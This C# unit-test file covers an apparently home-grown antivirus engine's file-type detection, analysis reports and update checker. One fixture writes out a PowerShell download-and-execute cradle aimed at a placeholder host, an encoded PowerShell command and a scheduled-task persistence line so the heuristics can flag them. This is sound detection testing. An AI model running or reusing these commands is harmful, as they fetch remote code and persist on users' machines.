using System.Net;
using System.Text;
using Xunit;
using AvFramework.Core.Analysis;
using AvFramework.Core.Heuristics;
using AvFramework.Core.Signatures;
using AvFramework.Core.Updates;

namespace AvFramework.Core.Tests;

/// <summary>文件类型识别：内容优先于扩展名（抓"伪装扩展名"）。</summary>
public sealed class FileTypeDetectorTests
{
    [Fact]
    public void PeContent_WithMatchingExtension_IsNotFlagged()
    {
        using var ws = new TempWorkspace();
        var path = ws.GetPath("sample.exe");
        File.WriteAllBytes(path, new byte[] { 0x4D, 0x5A, 0x90, 0x00, 0x03 });

        var info = FileTypeDetector.Detect(path);

        Assert.Equal("PE", info.Type);
        Assert.False(info.ExtensionMismatch);
    }

    [Fact]
    public void PeContent_WithTextExtension_IsFlaggedAsMismatch()
    {
        using var ws = new TempWorkspace();
        var path = ws.GetPath("invoice.txt");
        File.WriteAllBytes(path, new byte[] { 0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00 });

        var info = FileTypeDetector.Detect(path);

        Assert.Equal("PE", info.Type);
        Assert.True(info.ExtensionMismatch);
        Assert.Contains("伪装", info.Description);
    }

    [Fact]
    public void ZipContent_WithDocxExtension_IsNotFlagged()
    {
        using var ws = new TempWorkspace();
        var path = ws.GetPath("report.docx");
        File.WriteAllBytes(path, new byte[] { 0x50, 0x4B, 0x03, 0x04, 0x14, 0x00 });

        var info = FileTypeDetector.Detect(path);

        Assert.Equal("ZIP", info.Type);
        Assert.False(info.ExtensionMismatch); // docx 本身就是 zip 容器
    }

    [Fact]
    public void PlainText_IsDetectedAsText()
    {
        using var ws = new TempWorkspace();
        var path = ws.WriteFile("notes.log", "just some text\n");

        var info = FileTypeDetector.Detect(path);

        Assert.Equal("文本", info.Type);
        Assert.False(info.ExtensionMismatch);
    }

    [Fact]
    public void WebScriptContent_IsDetectedAndFlaggedAsMismatch()
    {
        using var ws = new TempWorkspace();
        // 注意：不要用真实 webshell 内容做测试——Windows Defender 会直接阻止读取
        // （"文件包含病毒"），这与本项目的检测逻辑无关。这里用无害的 <script> 片段。
        var path = ws.WriteFile("page.txt", "<script>console.log('hi')</script>");

        var info = FileTypeDetector.Detect(path);

        Assert.Contains("脚本", info.Type);
        Assert.True(info.ExtensionMismatch);
    }

    [Fact]
    public void MissingFile_ReturnsUnknownWithoutThrowing()
    {
        var info = FileTypeDetector.Detect(Path.Combine(Path.GetTempPath(), "no-such-" + Guid.NewGuid()));

        Assert.Equal("未知", info.Type);
    }
}

/// <summary>单文件深度分析报告。</summary>
public sealed class FileAnalysisTests
{
    [Fact]
    public async Task SuspiciousScript_IsReportedWithEvidence()
    {
        using var ws = new TempWorkspace();
        var store = new JsonSignatureStore(ws.GetPath("db", "signatures.json"));
        store.Load();

        var path = ws.WriteFile("dropper.ps1", string.Join("\n", new[]
        {
            "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x')",
            "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAoAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQA=",
            "schtasks /create /tn evil /tr evil.exe /sc onlogon"
        }));

        var service = new FileAnalysisService(store, new HeuristicOptions());
        var report = await service.AnalyzeAsync(path);

        Assert.Equal(64, report.Sha256.Length);
        Assert.Contains("启发式", report.Verdict);
        Assert.NotNull(report.Heuristics);
        Assert.True(report.Heuristics!.IsSuspicious);
        Assert.Contains("启发式评分", report.ToText());
        Assert.False(report.Whitelisted);
    }

    [Fact]
    public async Task BenignFile_IsReportedAsClean_WithDetectedType()
    {
        using var ws = new TempWorkspace();
        var store = new JsonSignatureStore(ws.GetPath("db", "signatures.json"));
        store.Load();

        var path = ws.WriteFile("hello.txt", "hello world\n");
        var service = new FileAnalysisService(store, new HeuristicOptions());

        var report = await service.AnalyzeAsync(path);

        Assert.Equal("未发现威胁特征", report.Verdict);
        Assert.Contains("文本", report.DetectedType);
        Assert.Empty(report.SignatureMatches);
    }

    [Fact]
    public async Task WhitelistedFile_IsMarkedInReport()
    {
        using var ws = new TempWorkspace();
        var store = new JsonSignatureStore(ws.GetPath("db", "signatures.json"));
        store.Load();

        var path = ws.WriteFile("benign.cmd", "echo hi\n");
        store.Database!.AddWhitelist(path, "test");

        var service = new FileAnalysisService(store, new HeuristicOptions());
        var report = await service.AnalyzeAsync(path);

        Assert.True(report.Whitelisted);
        Assert.Contains("白名单：是", report.ToText());
    }

    [Fact]
    public async Task TypeMismatch_IsSurfaced()
    {
        using var ws = new TempWorkspace();
        var store = new JsonSignatureStore(ws.GetPath("db", "signatures.json"));
        store.Load();

        var path = ws.GetPath("photo.jpg");
        File.WriteAllBytes(path, new byte[] { 0x4D, 0x5A, 0x90, 0x00 });

        var service = new FileAnalysisService(store, new HeuristicOptions());
        var report = await service.AnalyzeAsync(path);

        Assert.True(report.ExtensionMismatch);
        Assert.Contains("伪装", report.DetectedType);
    }
}

/// <summary>更新检查（桩 HTTP，不访问网络）。</summary>
public sealed class UpdateCheckerTests
{
    [Fact]
    public async Task NewerRelease_ReportsUpdate()
    {
        const string json = """
        {
          "tag_name": "v0.0.9",
          "html_url": "https://github.com/x/y/releases/tag/v0.0.9",
          "body": "notes",
          "prerelease": false
        }
        """;
        var handler = new StubHttpHandler(_ => Json(json));
        var checker = new UpdateChecker(new HttpClient(handler), new Version(0, 0, 7));

        var result = await checker.CheckAsync();

        Assert.True(result.Ok);
        Assert.True(result.HasUpdate);
        Assert.Equal("0.0.9", result.LatestVersion);
        Assert.Equal("https://github.com/x/y/releases/tag/v0.0.9", result.ReleaseUrl);
        Assert.Contains("发现新版本", result.Message);
    }

    [Fact]
    public async Task SameVersion_NoUpdate()
    {
        var handler = new StubHttpHandler(_ => Json("""{"tag_name":"v0.0.7","html_url":"u"}"""));
        var checker = new UpdateChecker(new HttpClient(handler), new Version(0, 0, 7));

        var result = await checker.CheckAsync();

        Assert.True(result.Ok);
        Assert.False(result.HasUpdate);
        Assert.Contains("已是最新", result.Message);
    }

    [Fact]
    public async Task Prerelease_IsIgnored()
    {
        var handler = new StubHttpHandler(_ => Json(
            """{"tag_name":"v0.1.0","html_url":"u","prerelease":true}"""));
        var checker = new UpdateChecker(new HttpClient(handler), new Version(0, 0, 7));

        var result = await checker.CheckAsync();

        Assert.False(result.HasUpdate);
        Assert.Contains("预发布", result.Message);
    }

    [Fact]
    public async Task NetworkFailure_ReturnsInfoNotException()
    {
        var handler = new StubHttpHandler(_ => throw new HttpRequestException("boom"));
        var checker = new UpdateChecker(new HttpClient(handler), new Version(0, 0, 7));

        var result = await checker.CheckAsync();

        Assert.False(result.Ok);
        Assert.Contains("网络错误", result.Message);
    }

    [Theory]
    [InlineData("v0.0.7", "0.0.7")]
    [InlineData("0.0.7", "0.0.7")]
    [InlineData("V1.2.3", "1.2.3")]
    public void VersionParsing_HandlesPrefixes(string tag, string expected)
    {
        Assert.True(UpdateChecker.TryParseVersion(tag, out var version));
        Assert.Equal(expected, version.ToString(3));
    }

    private static HttpResponseMessage Json(string json) => new(HttpStatusCode.OK)
    {
        Content = new StringContent(json, Encoding.UTF8, "application/json")
    };

    private sealed class StubHttpHandler : HttpMessageHandler
    {
        private readonly Func<HttpRequestMessage, HttpResponseMessage> _responder;

        public StubHttpHandler(Func<HttpRequestMessage, HttpResponseMessage> responder) => _responder = responder;

        protected override Task<HttpResponseMessage> SendAsync(
            HttpRequestMessage request,
            CancellationToken cancellationToken) =>
            Task.FromResult(_responder(request));
    }
}
